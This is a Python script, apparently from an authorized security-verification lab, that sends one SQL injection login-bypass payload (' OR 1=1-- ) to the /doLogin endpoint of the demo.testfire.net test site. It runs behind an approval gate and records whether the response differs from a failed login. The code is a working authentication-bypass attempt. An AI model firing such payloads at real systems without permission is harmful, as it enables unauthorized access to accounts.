"""The single approved third attempt on /doLogin, and nothing else.

Payload: `' OR 1=1-- ` (comment closes the password predicate the control left
open). A failed login answers 302 -> login.jsp; anything else is a possible
success and the caller must stop rather than explore.
"""
from __future__ import annotations

import json
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT))
from app import mutation  # noqa: E402

BASE = "http://demo.testfire.net:8080"
UA = "Udjat/1.2 (authorized verifier; final login POST)"
OUT = Path("labs/real-world/tf-r1")
PAYLOAD = "' OR 1=1-- "


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None


opener = urllib.request.build_opener(NoRedirect())
data = urllib.parse.urlencode({"uid": PAYLOAD, "passw": "x"}).encode()
if not mutation.permit("POST", BASE + "/doLogin", data,
                       "login SQLi final: one POST, uid=\"' OR 1=1-- \""):
    raise SystemExit("gate refused")

req = urllib.request.Request(BASE + "/doLogin", data=data, method="POST",
                             headers={"User-Agent": UA,
                                      "Content-Type": "application/x-www-form-urlencoded"})
try:
    with opener.open(req, timeout=20) as r:
        status, headers, page = r.status, dict(r.headers), r.read(4000).decode("utf-8", "replace")
except urllib.error.HTTPError as exc:
    status, headers, page = exc.code, dict(exc.headers or {}), exc.read(4000).decode("utf-8", "replace")
finally:
    time.sleep(1.3)

location = headers.get("Location") or headers.get("location") or ""
cookies = headers.get("Set-Cookie") or ""
row = {"payload": PAYLOAD, "status": status, "location": location,
       "len": len(page), "set_cookie": bool(cookies),
       "page": " ".join(page.split())[:200]}
print("POST /doLogin")
print("  uid  :", repr(PAYLOAD))
print("  ->", status, "Location:", repr(location), "len:", len(page),
      "Set-Cookie:", bool(cookies))
print("  page:", row["page"][:160])
same_as_failure = (status == 302 and location == "login.jsp")
row["same_as_failure"] = same_as_failure
row["verdict"] = ("no signal: identical to the failed-login signature"
                  if same_as_failure else "DIFFERENT response — possible success")
print("VERDICT:", row["verdict"])
(OUT / "dologin-sqli3.json").write_text(json.dumps(row, indent=2), encoding="utf-8")
